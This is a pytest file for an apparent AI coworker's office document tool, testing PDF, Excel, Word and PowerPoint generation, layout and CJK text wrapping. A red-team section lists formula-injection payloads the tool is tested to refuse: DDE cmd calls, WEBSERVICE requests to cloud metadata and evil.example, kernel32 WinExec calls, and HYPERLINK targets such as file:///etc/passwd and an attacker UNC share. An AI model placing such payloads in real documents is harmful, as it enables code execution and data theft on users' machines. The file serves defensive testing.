"""Regression & craft tests for Phase 1 Office fixes (Breakpoints #3 and #4).

Covers:
1. `office_document` schema compacted <= 1,750 chars so real `search_tools` never triggers `spill:`.
2. `create_pdf` inline tables (blocks & sections[].table/tables), mixed CJK+English safe wrapping
   (no mid-word splits like `Windo`/`ws`, kinsoku punctuation rules, lossless pypdf extraction),
   callout titles, numbered footers (CJK & Helvetica fallback), and real pypdfium2 rendering.
3. `create_xlsx` chart row slicing (`row_start`/`row_end`) + row-oriented series (`series_rows` /
   `category_row`), plus `row_formats`, `cell_formats`, and auto-percentage ratio row detection
   without breaking column-level `number_formats`.
4. `create_docx` callout title fidelity (`sections[].callout` as str or `{title, text}` and
   `blocks` callout dicts).
5. `create_pptx` long subtitle adaptive sizing/anti-overlap and `chart` layout right-side
   `takeaway`/`bullets` insight column (plus XML attribute injection safety).
"""

from __future__ import annotations

import json
import zipfile
from pathlib import Path
from typing import Any
from xml.etree import ElementTree as ET

import pytest

from coworker.agents.base import AgentContext
from coworker.catalog import expand
from coworker.office_preview import extract_office_preview
from coworker.providers import ToolCall
from coworker.roots import RootDir
from coworker.server.manager import SessionManager
from coworker.tools import ToolRegistry
from coworker.tools.office_docs import office_document_tools
from coworker.tools.spill import TOOL_OUTPUT_MAX_CHARS
from coworker.tools.tool_directory import search_function


def _registry(ws: Path, roots: Any = None) -> ToolRegistry:
    ctx = AgentContext(workspace=ws, roots=roots)
    reg = ToolRegistry()
    reg.register_all(expand(["files"], ctx))
    return reg


# ── 1. Schema Compactness & Zero `search_tools` Spill ───────────────────────


def test_office_document_schema_compact_and_search_tools_never_spills(tmp_path: Path):
    ws = tmp_path / "ws"
    (ws / ".coworker").mkdir(parents=True)
    # Default config has tool_output_spill = True (2,000-char threshold)
    manager = SessionManager(workspace=ws, data_dir=tmp_path / ".coworker-data")
    engine = manager.get_engine("s-office-schema", agent="cowork", workspace=str(ws))
    assert engine.tool_spill_root is not None

    loaded: set[str] = set()
    st = search_function(engine.registry, loaded)

    # Exact-name search must stay strictly <= 1,750 chars and never spill
    res_exact = st("office_document")
    assert res_exact["ok"] is True
    assert res_exact["count"] == 1
    assert res_exact["tools"][0]["name"] == "office_document"

    serialized = json.dumps(res_exact, default=str)
    assert len(serialized) <= 1_750, f"search_tools('office_document') too large: {len(serialized)} chars"
    assert len(serialized) < TOOL_OUTPUT_MAX_CHARS

    msg = engine._tool_result_message(
        ToolCall(id="call-search-1", name="search_tools", arguments={"query": "office_document"}),
        res_exact,
    )
    assert "_spill" not in msg, f"search_tools triggered spill: {msg.get('_spill')}"
    assert "spill:" not in str(msg["content"])
    assert "spilled to disk" not in str(msg["content"])
    assert '"office_document"' in str(msg["content"])

    # Even a longer realistic query must stay < 1,800 chars and never spill
    res_long = st("office_document create_pdf create_xlsx")
    serialized_long = json.dumps(res_long, default=str)
    assert len(serialized_long) < 1_800, f"longer query payload too large: {len(serialized_long)} chars"
    msg_long = engine._tool_result_message(
        ToolCall(id="call-search-2", name="search_tools", arguments={"query": "office_document create_pdf create_xlsx"}),
        res_long,
    )
    assert "_spill" not in msg_long
    assert "spill:" not in str(msg_long["content"])

    # Verify all actions and key new parameters remain clearly documented in schema
    fn_schema = res_exact["tools"][0]["schema"]["function"]
    params = fn_schema["parameters"]["properties"]
    assert set(params["action"]["enum"]) == {
        "create_docx",
        "create_xlsx",
        "create_pptx",
        "create_pdf",
        "read_docx",
        "replace_docx_text",
        "read_xlsx",
        "read_pptx",
        "read_pdf",
    }
    spec_desc = params["spec"]["description"]
    for token in (
        "blocks",
        "sections",
        "table|tables",
        "row_start",
        "row_end",
        "category_row",
        "series_rows",
        "row_formats",
        "cell_formats",
        "takeaway",
        "paragraph_number",
        "table_number",
        "row_number",
        "cell_number",
        "source_path",
        "source_sha256",
        "read_docx sha256",
        "writable path",
        "new path",
    ):
        assert token in spec_desc, f"Missing key parameter {token!r} in spec.description"

    # Discoverability via common format keywords remains intact
    for kw in ("pdf", "xlsx", "docx", "pptx", "excel", "word", "read_docx", "replace_docx_text"):
        hit_names = {t["name"] for t in st(kw)["tools"]}
        assert "office_document" in hit_names, f"search_tools({kw!r}) missed office_document"


# ── 2. `create_pdf`: Inline Tables, Mixed CJK+English Wrapping & Page Numbers


def test_create_pdf_inline_tables_safe_english_wrapping_page_numbers_and_render(tmp_path: Path):
    import pypdfium2 as pdfium
    from pypdf import PdfReader

    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_pdf",
            "path": "reports/架构白皮书.pdf",
            "title": "KDNA Work 跨平台交付架构白皮书",
            "subtitle": "桌面 App（macOS/Linux/Windows）+ CLI 综合评测",
            "spec": {
                "page_size": "A4",
                "footer": "KDNA Work 内部评测",
                "sections": [
                    {
                        "heading": "一、跨平台产品形态",
                        "paragraphs": [
                            "KDNA Work 提供开箱即用的桌面 App（macOS/Linux/Windows）+ CLI 一体化交付环境，"
                            "通过进程内文档生成与写后自检保障企业级交付质量，绝不在行尾将 Windows 或 Linux 单词腰斩。"
                        ],
                        "callout": {
                            "title": "核心安全原则",
                            "text": "所有产物在授权工作区内原子落盘，并在桌面 App（macOS/Linux/Windows）+ CLI 下保持一致行为。",
                        },
                        "table": {
                            "title": "表 1：核心运行形态（内联于第一章）",
                            "headers": ["模块", "运行形态", "关键特性"],
                            "rows": [
                                ["文档生成", "桌面 App（macOS/Linux/Windows）+ CLI", "原生输出 .docx/.xlsx/.pptx/.pdf"],
                                ["安全预览", "桌面 App（macOS/Linux/Windows）", "防 Zip-Bomb、防 XXE、防路径穿越"],
                            ],
                        },
                    },
                    {
                        "heading": "二、季度指标核验",
                        "paragraphs": [
                            "第二章紧接在表 1 之后展开，验证表格严格按正文流内联排布，不再统一甩到文末。"
                            "以下长段落用于触发自然跨页与多行混排：涵盖 FastAPI、openpyxl、ReportLab、"
                            "桌面 App（macOS/Linux/Windows）+ CLI、毛利率 68.5% 以及 NDR 122.0% 等混合术语。"
                        ]
                        * 4,
                        "tables": [
                            {
                                "title": "表 2：季度核心财务指标（内联于第二章）",
                                "headers": ["指标", "Q1", "Q2", "Q3", "Q4"],
                                "rows": [
                                    ["营业收入（万元）", "680", "760", "850", "930"],
                                    ["毛利率", "67.6%", "68.4%", "68.8%", "69.4%"],
                                ],
                            }
                        ],
                    },
                    {
                        "heading": "三、后续实施路线",
                        "paragraphs": [
                            "第三章位于表 2 之后，用于验证多表按流排布与多页页码连续递增。"
                            "桌面 App（macOS/Linux/Windows）+ CLI 将持续打磨中文商业排版与自动化验证。"
                        ]
                        * 4,
                    },
                ],
            },
        },
    )
    assert res["ok"] is True, res
    assert res["cjk_enabled"] is True
    assert res["table_count"] == 2
    assert res["verification"]["ok"] is True
    assert res["verification"]["page_count"] >= 2

    pdf_path = tmp_path / "reports" / "架构白皮书.pdf"
    reader = PdfReader(str(pdf_path))
    total_pages = len(reader.pages)
    assert total_pages >= 2
    page_texts = [(p.extract_text() or "") for p in reader.pages]
    full_text = "\n".join(page_texts)

    # 1. Inline table ordering: Section 1 -> Table 1 -> Section 2 -> Table 2 -> Section 3
    pos_sec1 = full_text.index("一、跨平台产品形态")
    pos_tbl1 = full_text.index("表 1：核心运行形态")
    pos_sec2 = full_text.index("二、季度指标核验")
    pos_tbl2 = full_text.index("表 2：季度核心财务指标")
    pos_sec3 = full_text.index("三、后续实施路线")
    assert pos_sec1 < pos_tbl1 < pos_sec2 < pos_tbl2 < pos_sec3

    # 2. Callout title & body preserved
    assert "核心安全原则" in full_text

    # 3. English words intact: NO mid-word splits, NO NUL/ZWSP glyph leaks
    assert "\x00" not in full_text
    assert "\u200b" not in full_text
    assert "Windows" in full_text
    assert "macOS" in full_text
    assert "Linux" in full_text
    for bad_split in ("Windo\nws", "Wind\nows", "Win\ndows", "Li\nnux", "Lin\nux", "mac\nOS"):
        assert bad_split not in full_text, f"Found mid-word split {bad_split!r} in PDF text"

    # 4. Page footer & page numbers rendered on every page
    for p_idx, p_txt in enumerate(page_texts, start=1):
        assert f"第 {p_idx} 页 / 共 {total_pages} 页" in p_txt, f"Missing page number on page {p_idx}: {p_txt!r}"
        assert "KDNA Work 内部评测" in p_txt

    # 5. Real pypdfium2 rasterization succeeds with valid non-empty pages
    doc = pdfium.PdfDocument(str(pdf_path))
    assert len(doc) == total_pages
    for idx in range(len(doc)):
        img = doc[idx].render(scale=1.5).to_pil()
        assert img.width > 500 and img.height > 700
        # Must not be a blank white image
        extrema = img.convert("L").getextrema()
        assert extrema[0] < 180, f"Page {idx + 1} appears blank"


def test_create_pdf_blocks_inline_flow_and_helvetica_page_footer(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from pypdf import PdfReader
    import coworker.tools.office_docs as od

    reg = _registry(tmp_path)
    # 1. Explicit `blocks` flow keeps exact interleaved order
    res = reg.execute(
        "office_document",
        {
            "action": "create_pdf",
            "path": "blocks_flow.pdf",
            "title": "流式块排版测试",
            "spec": {
                "blocks": [
                    {"type": "heading", "level": 1, "text": "章节甲"},
                    {"type": "paragraph", "text": "正文甲：支持桌面 App（macOS/Linux/Windows）+ CLI。"},
                    {
                        "type": "table",
                        "headers": ["项", "值"],
                        "rows": [["平台", "macOS/Linux/Windows"]],
                    },
                    {"type": "heading", "level": 1, "text": "章节乙"},
                    {"type": "callout", "title": "提示标题", "text": "提示正文内容。"},
                    {"type": "paragraph", "text": "正文乙紧跟提示框之后。"},
                ]
            },
        },
    )
    assert res["ok"] is True, res
    txt = "\n".join(p.extract_text() or "" for p in PdfReader(str(tmp_path / "blocks_flow.pdf")).pages)
    assert txt.index("正文甲") < txt.index("macOS/Linux/Windows") < txt.index("章节乙") < txt.index("提示标题") < txt.index("正文乙")
    assert "第 1 页 / 共 1 页" in txt

    # 2. Helvetica fallback renders ASCII page footer cleanly (`Page 1 / 1`)
    monkeypatch.setattr(
        od,
        "resolve_pdf_fonts",
        lambda *_a, **_kw: ("Helvetica", "Helvetica-Bold", False, "builtin:Helvetica"),
    )
    res_en = reg.execute(
        "office_document",
        {
            "action": "create_pdf",
            "path": "en_footer.pdf",
            "title": "English Fallback Report",
            "spec": {"paragraphs": ["Clean ASCII layout for Windows, macOS, and Linux."]},
        },
    )
    assert res_en["ok"] is True, res_en
    en_txt = "\n".join(p.extract_text() or "" for p in PdfReader(str(tmp_path / "en_footer.pdf")).pages)
    assert "Page 1 / 1" in en_txt


# ── 3. `create_xlsx`: Chart Row Slicing, Row-Oriented Series & Row/Cell Formats


def test_create_xlsx_row_cell_auto_ratio_formats_and_sliced_charts(tmp_path: Path):
    from openpyxl import load_workbook

    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "finance/经营看板.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "财务核心指标",
                        "title": "2026 季度核心财务模型",
                        "headers": ["指标", "Q1", "Q2", "Q3", "Q4", "全年"],
                        "rows": [
                            ["营业收入（万元）", 680, 760, 850, 930, "=SUM(B3:E3)"],     # Row 3
                            ["营业成本（万元）", 220, 240, 265, 285, "=SUM(B4:E4)"],     # Row 4
                            ["毛利率", 0.676, 0.684, 0.688, 0.694, "=(F3-F4)/F3"],       # Row 5 (row_formats by title + cell_formats)
                            ["净留存率 (NDR)", 1.12, 1.15, 1.18, 1.22, "=AVERAGE(B6:E6)"],  # Row 6 (auto-ratio -> 0.0%)
                            ["研发占比", 0.22, 0.21, 0.20, 0.19, "=AVERAGE(B7:E7)"],     # Row 7 (auto-ratio -> 0.0%)
                            ["客户转化率(%)", 67.6, 68.4, 68.8, 69.4, "=AVERAGE(B8:E8)"],  # Row 8 (>2, MUST NOT turn into %)
                            ["自定义行号行", 0.35, 0.38, 0.41, 0.44, "=AVERAGE(B9:E9)"],  # Row 9 (row_formats by row index)
                        ],
                        "number_formats": {"B": "#,##0", "C": "#,##0", "D": "#,##0", "E": "#,##0", "F": "#,##0"},
                        "row_formats": {"毛利率": "0.00%", 9: "0.0%"},
                        "cell_formats": {"B5": "0.000%"},
                        "charts": [
                            {
                                "type": "bar",
                                "title": "季度收入与成本（万元）",
                                "category_row": 2,
                                "series_rows": [3, 4],
                                "data_cols": [2, 3, 4, 5],
                                "position": "H2",
                            },
                            {
                                "type": "line",
                                "title": "毛利率与 NDR 趋势",
                                "category_row": 2,
                                "series_rows": ["毛利率", "NDR"],
                                "data_cols": [2, 3, 4, 5],
                                "position": "H20",
                            },
                        ],
                    },
                    {
                        "name": "分季纵表",
                        "headers": ["季度", "收入（万元）", "毛利（万元）"],
                        "rows": [
                            ["Q1", 680, 460],       # Row 2
                            ["Q2", 760, 520],       # Row 3
                            ["Q3", 850, 585],       # Row 4
                            ["Q4", 930, 645],       # Row 5
                            ["毛利率", 0.68, 0.69],  # Row 6 (excluded from chart via row_start/row_end!)
                        ],
                        "number_formats": {"B": "#,##0", "C": "#,##0"},
                        "charts": [
                            {
                                "type": "bar",
                                "title": "Q1-Q4 收入毛利（排除比率行）",
                                "category_col": 1,
                                "data_cols": ["B", "C"],
                                "row_start": 2,
                                "row_end": 5,
                                "position": "E2",
                            }
                        ],
                    },
                ]
            },
        },
    )
    assert res["ok"] is True, res
    assert res["chart_count"] == 3
    assert res["verification"]["ok"] is True

    wb = load_workbook(str(tmp_path / "finance" / "经营看板.xlsx"), data_only=False)
    try:
        ws = wb["财务核心指标"]
        # Absolute revenue/cost rows preserve column-level number_formats
        assert ws["B3"].number_format == "#,##0"
        assert ws["F3"].number_format == "#,##0"
        assert ws["B4"].number_format == "#,##0"

        # cell_formats overrides row_formats on B5; row_formats applies to C5..F5
        assert ws["B5"].number_format == "0.000%"
        assert ws["C5"].number_format == "0.00%"
        assert ws["F5"].number_format == "0.00%"
        assert ws["A5"].number_format != "0.00%"  # label cell untouched

        # Auto-ratio detection applies friendly 0.0% to NDR (values 1.12..1.22 in [-2, 2]) and 研发占比 (0.19..0.22)
        assert ws["B6"].number_format == "0.0%"
        assert ws["F6"].number_format == "0.0%"
        assert ws["B7"].number_format == "0.0%"
        assert ws["F7"].number_format == "0.0%"

        # Row 8 has values 67.6..69.4 (outside [-2, 2]): NOT falsely turned into percentage format
        assert "%" not in ws["B8"].number_format

        # Row 9 matched explicitly by 1-based worksheet row number in row_formats
        assert ws["B9"].number_format == "0.0%"
        assert ws["F9"].number_format == "0.0%"
        assert ws["A9"].number_format != "0.0%"

        # Verify row-oriented charts keep absolute rows and ratio rows cleanly separated
        assert len(ws._charts) == 2
        ch_rev, ch_ratio = ws._charts
        rev_refs = [s.val.numRef.f for s in ch_rev.series]
        assert len(rev_refs) == 2
        assert all("$B$3:$E$3" in r or "$B$4:$E$4" in r for r in rev_refs)
        assert not any("$5" in r or "$6" in r or "$F$" in r for r in rev_refs)

        ratio_refs = [s.val.numRef.f for s in ch_ratio.series]
        assert len(ratio_refs) == 2
        assert all("$B$5:$E$5" in r or "$B$6:$E$6" in r for r in ratio_refs)

        # Verify column-oriented row_start/row_end chart excludes Row 6 ratio row & preserves header titles
        ws2 = wb["分季纵表"]
        assert len(ws2._charts) == 1
        ch_vert = ws2._charts[0]
        assert len(ch_vert.series) == 2
        vert_refs = [s.val.numRef.f for s in ch_vert.series]
        assert any("$B$2:$B$5" in r for r in vert_refs)
        assert any("$C$2:$C$5" in r for r in vert_refs)
        assert not any("$6" in r for r in vert_refs)
        titles = [s.title.v for s in ch_vert.series if s.title and s.title.v]
        assert titles == ["收入（万元）", "毛利（万元）"]
    finally:
        wb.close()

    # read_xlsx round-trip remains clean
    rd = reg.execute("office_document", {"action": "read_xlsx", "path": "finance/经营看板.xlsx"})
    assert rd["ok"] is True
    assert rd["sheet_names"] == ["财务核心指标", "分季纵表"]


# ── 4. `create_docx`: Callout Title Fidelity ────────────────────────────────


def test_create_docx_callout_supports_string_and_titled_dict_in_sections_and_blocks(tmp_path: Path):
    from docx import Document

    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_docx",
            "path": "docs/callout_fidelity.docx",
            "title": "Callout 保真验证文档",
            "spec": {
                "blocks": [
                    {
                        "type": "callout",
                        "title": "执行摘要提示",
                        "text": "通过 blocks 传入的 callout 必须完整保留加粗小标题与正文。",
                    }
                ],
                "sections": [
                    {
                        "heading": "一、字典形态 Callout",
                        "paragraphs": ["验证 sections[].callout 为 dict 时不丢失小标题。"],
                        "callout": {
                            "title": "风险提示",
                            "text": "需在 Q1 前完成跨平台客户端签名与灰度发布。",
                        },
                    },
                    {
                        "heading": "二、纯文本形态 Callout（向后兼容）",
                        "callout": "保持原有字符串 callout 语法 100% 兼容。",
                    },
                ],
            },
        },
    )
    assert res["ok"] is True, res
    assert res["verification"]["ok"] is True

    target = tmp_path / "docs" / "callout_fidelity.docx"
    doc = Document(str(target))

    # Inspect callout paragraphs directly via python-docx
    p_by_text = {p.text: p for p in doc.paragraphs if p.text.strip()}

    block_callout = next((p for txt, p in p_by_text.items() if "执行摘要提示" in txt), None)
    assert block_callout is not None
    assert "通过 blocks 传入的 callout" in block_callout.text
    assert block_callout.runs[0].text.strip() == "执行摘要提示"
    assert block_callout.runs[0].bold is True
    assert any("通过 blocks 传入的 callout" in r.text and not r.bold for r in block_callout.runs[1:])

    sec_callout = next((p for txt, p in p_by_text.items() if "风险提示" in txt), None)
    assert sec_callout is not None
    assert "需在 Q1 前完成跨平台客户端签名" in sec_callout.text
    assert sec_callout.runs[0].text.strip() == "风险提示"
    assert sec_callout.runs[0].bold is True

    str_callout = next((p for txt, p in p_by_text.items() if "保持原有字符串 callout" in txt), None)
    assert str_callout is not None

    # Zero-dependency preview extracts both titles and bodies
    preview = extract_office_preview("docs/callout_fidelity.docx", [tmp_path], base_root=tmp_path)
    assert preview["ok"] is True
    joined = "\n".join(b.get("text", "") for b in preview["blocks"])
    assert "执行摘要提示" in joined
    assert "风险提示" in joined
    assert "保持原有字符串 callout" in joined


# ── 5. `create_pptx`: Long Subtitle Anti-Overlap & Chart Insight Sidebar ────


def test_create_pptx_long_subtitle_no_overlap_and_chart_insights_column(tmp_path: Path):
    from pptx import Presentation
    from pptx.util import Inches

    long_subtitle = (
        "本页汇总 2026 年 Q1 至 Q4 全渠道收入增长趋势、区域结构变化、企业级客户续费率提升幅度以及"
        "桌面 App（macOS/Linux/Windows）+ CLI 标准化上线带来的毛利率改善与研发效率红利评估。"
    )
    assert 80 <= len(long_subtitle) <= 115

    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_pptx",
            "path": "decks/高管复盘.pptx",
            "title": "2026 年度经营与产品汇报",
            "subtitle": "董事会评审材料",
            "spec": {
                "theme": "navy",
                "slides": [
                    {
                        "layout": "table",
                        "title": "核心财务指标对比",
                        "subtitle": long_subtitle,
                        "table": {
                            "headers": ["指标", "Q1", "Q2", "Q3", "Q4"],
                            "rows": [
                                ["营业收入（万元）", "680", "760", "850", "930"],
                                ["毛利率", "67.6%", "68.4%", "68.8%", "69.4%"],
                            ],
                        },
                    },
                    {
                        "layout": "chart",
                        "title": "季度营收趋势与核心洞察",
                        "subtitle": long_subtitle,
                        "takeaway": "全年总营收 3,220 万元，Q4 环比增长 9.4%。",
                        "bullets": [
                            "企业版续费驱动 NDR 提升至 122%",
                            "交付自动化推动综合毛利率连续四季度抬升",
                            "桌面端与 CLI 双入口缩短客户上线周期 40%",
                        ],
                        "chart": {
                            "type": "column",
                            "title": "季度收入（万元）",
                            "categories": ["Q1", "Q2", "Q3", "Q4"],
                            "series": [{"name": "实际收入", "values": [680, 760, 850, 930]}],
                        },
                    },
                ],
            },
        },
    )
    assert res["ok"] is True, res
    assert res["slide_count"] == 3
    assert res["chart_count"] == 1
    assert res["table_count"] == 1
    assert res["verification"]["ok"] is True

    target = tmp_path / "decks" / "高管复盘.pptx"
    prs = Presentation(str(target))

    # Slide 2 (index 1): Table slide with long subtitle — zero overlap
    table_slide = prs.slides[1]
    sub_shape_tbl = next(
        sh for sh in table_slide.shapes if sh.has_text_frame and long_subtitle[:20] in sh.text_frame.text
    )
    tbl_shape = next(sh for sh in table_slide.shapes if sh.has_table)
    sub_font_pt = sub_shape_tbl.text_frame.paragraphs[0].runs[0].font.size.pt
    assert sub_font_pt <= 11.5, f"Long subtitle font not scaled down: {sub_font_pt}pt"
    assert sub_shape_tbl.height > Inches(0.45), "Long subtitle box height did not expand"
    assert tbl_shape.top >= sub_shape_tbl.top + sub_shape_tbl.height + Inches(0.10), (
        f"Table overlaps subtitle: tbl.top={tbl_shape.top}, sub.bottom={sub_shape_tbl.top + sub_shape_tbl.height}"
    )
    assert tbl_shape.top + tbl_shape.height <= Inches(6.85)

    # Slide 3 (index 2): Chart slide with long subtitle + right-side insight sidebar
    chart_slide = prs.slides[2]
    sub_shape_ch = next(
        sh for sh in chart_slide.shapes if sh.has_text_frame and long_subtitle[:20] in sh.text_frame.text
    )
    ch_shape = next(sh for sh in chart_slide.shapes if sh.has_chart)
    insight_shape = next(
        sh
        for sh in chart_slide.shapes
        if sh.has_text_frame and "全年总营收 3,220 万元" in sh.text_frame.text
    )
    assert "核心洞察" in insight_shape.text_frame.text

    # Vertical anti-overlap with subtitle and footer
    assert ch_shape.top >= sub_shape_ch.top + sub_shape_ch.height + Inches(0.10)
    assert insight_shape.top >= sub_shape_ch.top + sub_shape_ch.height + Inches(0.10)
    assert ch_shape.top + ch_shape.height <= Inches(6.85)
    assert insight_shape.top + insight_shape.height <= Inches(6.85)

    # Horizontal two-column separation: left chart, right insight panel
    assert ch_shape.left + ch_shape.width + Inches(0.15) <= insight_shape.left
    assert "全年总营收 3,220 万元" in insight_shape.text_frame.text
    assert "企业版续费驱动 NDR 提升至 122%" in insight_shape.text_frame.text

    # Preview extraction captures chart slide insight lines
    preview = extract_office_preview("decks/高管复盘.pptx", [tmp_path], base_root=tmp_path)
    assert preview["ok"] is True
    slide3_body = "\n".join(preview["slides"][2]["body_lines"])
    assert "全年总营收 3,220 万元" in slide3_body
    assert "交付自动化推动综合毛利率" in slide3_body


def test_create_pptx_chart_insight_panel_preserves_xml_attribute_injection_guard(tmp_path: Path):
    tool = office_document_tools([RootDir(tmp_path, writable=True)])[0]
    res = tool(
        action="create_pptx",
        path="safe_chart.pptx",
        spec={
            "font": 'PingFang" injected="true',
            "slides": [
                {
                    "layout": "chart",
                    "title": "Security Check",
                    "takeaway": "Safe takeaway",
                    "bullets": ["Safe bullet"],
                    "chart": {
                        "type": "column",
                        "categories": ["Q1", "Q2"],
                        "series": [{"name": "S1", "values": [10, 20]}],
                    },
                }
            ],
        },
    )
    assert res["ok"] is True, res
    with zipfile.ZipFile(tmp_path / "safe_chart.pptx", "r") as zf:
        slide_xml = zf.read("ppt/slides/slide1.xml").decode("utf-8")
    root = ET.fromstring(slide_xml)
    ea_nodes = [el for el in root.iter() if el.tag.endswith("}ea")]
    assert ea_nodes
    for ea in ea_nodes:
        assert "injected" not in ea.attrib
        assert ea.attrib.get("typeface") == 'PingFang" injected="true'


# ── 6. Red-Team Audit Regressions (P1-8, P2-9, P2-10) ───────────────────────


@pytest.mark.parametrize(
    "unsafe_payload",
    [
        # DDE pipe expressions (=, +, -, @, whitespace/ctrl prefix, quoted server)
        "=cmd|' /C calc'!A0",
        "=CMD|'/C calc'!A0",
        "+cmd|' /C calc'!A0",
        "-cmd|' /C calc'!A0",
        "@cmd|' /C calc'!A0",
        "=MSEXCEL|'\\..\\..\\..\\Windows\\System32\\cmd.exe /c calc.exe'!''",
        "=1+1+cmd|'/C calc'!A0",
        "+2+3+cmd|' /C calc'!A0",
        "-2+3+cmd|' /C calc'!A0",
        "@SUM(1+1)*cmd|' /C calc'!A0",
        "='cmd'|' /C calc'!A0",
        "   =cmd|' /C calc'!A0",
        "\x00=cmd|' /C calc'!A0",
        "=1+1|foo!bar",
        # High-risk execution & external-network functions (case-insensitive, _xlfn., nested)
        '=WEBSERVICE("http://127.0.0.1:8080/")',
        '=webservice("http://169.254.169.254/latest/meta-data/")',
        '=_xlfn.WEBSERVICE("http://127.0.0.1:8080/")',
        '=WEBSERVICE ("http://127.0.0.1:8080/")',
        '=IF(A1>0, WEBSERVICE("http://evil.example/"), "")',
        '+WEBSERVICE("http://127.0.0.1:8080/")',
        '{=WEBSERVICE("http://127.0.0.1:8080/")}',
        '=RTD("progid", "", "topic")',
        '=CALL("kernel32", "WinExec", "JC", "calc.exe", 1)',
        '=exec("calc.exe")',
        '=REGISTER.ID("kernel32", "WinExec", "JC")',
        '=IMPORTXML("http://127.0.0.1/", "//a")',
        '=IMPORTDATA("http://127.0.0.1/secret.csv")',
        '=IMPORTFEED("http://127.0.0.1/rss")',
        '=IMPORTHTML("http://127.0.0.1/", "table", 1)',
        '=IMPORTRANGE("spreadsheet_key", "Sheet1!A1:B2")',
        '=FILTERXML(A1, "//node")',
        '=_xlfn.FILTERXML(A1, "//node")',
        # Unsafe HYPERLINK targets (non-http(s), UNC, dynamic/obfuscated, nested, semicolon)
        '=HYPERLINK("file:///etc/passwd", "Open")',
        '=HYPERLINK("FILE:///C:/Windows/System32/cmd.exe", "Run")',
        '=HYPERLINK("javascript:alert(1)", "Click")',
        '=HYPERLINK("vbscript:msgbox(1)", "Click")',
        '=HYPERLINK("data:text/html,<script>alert(1)</script>", "View")',
        '=HYPERLINK("smb://10.0.0.1/share/pwn.exe", "Share")',
        '=HYPERLINK("\\\\attacker\\share\\pwn.exe", "UNC")',
        '=HYPERLINK("ms-msdt:/id PCWDiagnostic", "Help")',
        '=HYPERLINK("fi" & "le:///etc/passwd", "Concat")',
        '=HYPERLINK(A1, "Dynamic")',
        '=HYPERLINK("http://" & A1, "EmptyHost")',
        '=IF(A1>0, HYPERLINK("https://example.com"), HYPERLINK("file:///etc/passwd"))',
        '=HYPERLINK("file:///etc/passwd"; "Euro")',
        '+HYPERLINK("file:///etc/passwd", "Plus")',
        '=_xlfn.HYPERLINK("file:///etc/passwd", "Xlfn")',
    ],
)
def test_p1_8_create_xlsx_blocks_dde_and_dangerous_external_formulas(tmp_path: Path, unsafe_payload: str):
    reg = _registry(tmp_path)
    out = tmp_path / "blocked.xlsx"
    res = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "blocked.xlsx",
            "spec": {
                "headers": ["Label", "Payload"],
                "rows": [["Test", unsafe_payload]],
            },
        },
    )
    assert res["ok"] is False, f"Unsafe payload was not blocked: {unsafe_payload!r}"
    assert res.get("refused") is True
    assert res["code"] == "unsafe_formula"
    assert not out.exists(), f"Blocked workbook must not be written to disk: {unsafe_payload!r}"


def test_p1_8_create_xlsx_blocks_unsafe_formulas_in_title_headers_summary_without_clobbering(tmp_path: Path):
    reg = _registry(tmp_path)
    existing = tmp_path / "keep_clean.xlsx"
    ok_res = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "keep_clean.xlsx",
            "spec": {"headers": ["A", "B"], "rows": [["ok", 1]]},
        },
    )
    assert ok_res["ok"] is True
    orig_bytes = existing.read_bytes()

    for bad_spec in (
        {"title": "=cmd|' /C calc'!A0", "headers": ["A"], "rows": [["x"]]},
        {"headers": ["A", '=WEBSERVICE("http://127.0.0.1/")'], "rows": [["x", 1]]},
        {"headers": ["A", "B"], "rows": [["x", 1]], "summary_row": ["Total", '=EXEC("calc")']},
    ):
        res = reg.execute("office_document", {"action": "create_xlsx", "path": "keep_clean.xlsx", "spec": bad_spec})
        assert res["ok"] is False
        assert res.get("refused") is True
        assert res["code"] == "unsafe_formula"
        assert existing.read_bytes() == orig_bytes


def test_p1_8_create_xlsx_preserves_safe_formulas_cross_sheet_and_http_hyperlinks(tmp_path: Path):
    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "safe_formulas.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "Q1 | Q2",
                        "headers": ["指标", "数值", "链接与说明"],
                        "rows": [
                            ["营收", 680, '=HYPERLINK("https://example.com/report?a=1,2", "查看报告")'],
                            ["成本", 220, '=HYPERLINK("http://docs.example.org/guide")'],
                            ["动态链接", 100, '=HYPERLINK("https://example.com/item/" & A2, "详情")'],
                            ["字面量安全", 50, '=IF(B2>0, "WEBSERVICE(x)|ok", "no")'],
                            ["同比文本", "+28%", "- Option A | Great!"],
                            ["环比文本", "-15%", "- API CALL(v2) latency"],
                            ["负责人", "@team", "RECALL(notes)"],
                        ],
                        "summary_row": ["合计", "=SUM(B2:B5)", "=AVERAGE(B2:B5)"],
                    },
                    {
                        "name": "汇总",
                        "headers": ["项", "跨表公式"],
                        "rows": [
                            ["引用含竖线表名", "='Q1 | Q2'!B2 + 'Q1 | Q2'!B3"],
                            ["条件判断", "=IF(B2>500, B2*0.1, 0)"],
                        ],
                    },
                ]
            },
        },
    )
    assert res["ok"] is True, res
    assert res["formula_count"] >= 8
    rd = reg.execute("office_document", {"action": "read_xlsx", "path": "safe_formulas.xlsx"})
    assert rd["ok"] is True
    s0_formulas = {f["cell"]: f["formula"] for f in rd["sheets"][0]["formulas"]}
    assert s0_formulas["B9"] == "=SUM(B2:B5)"
    assert s0_formulas["C2"] == '=HYPERLINK("https://example.com/report?a=1,2", "查看报告")'
    s1_formulas = {f["cell"]: f["formula"] for f in rd["sheets"][1]["formulas"]}
    assert s1_formulas["B2"] == "='Q1 | Q2'!B2 + 'Q1 | Q2'!B3"


def test_p2_9_create_xlsx_tolerates_invalid_chart_params_and_sanitizes_xml_ctrl_chars(tmp_path: Path):
    from openpyxl import load_workbook
    from coworker.tools.office_docs import _XML_ILLEGAL_CTRL_RE

    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "resilient_charts.xlsx",
            "spec": {
                "font": "PingFang SC\x00",
                "sheets": [
                    {
                        "name": "经营\x00数据",
                        "title": "季度\x01模型\x0b",
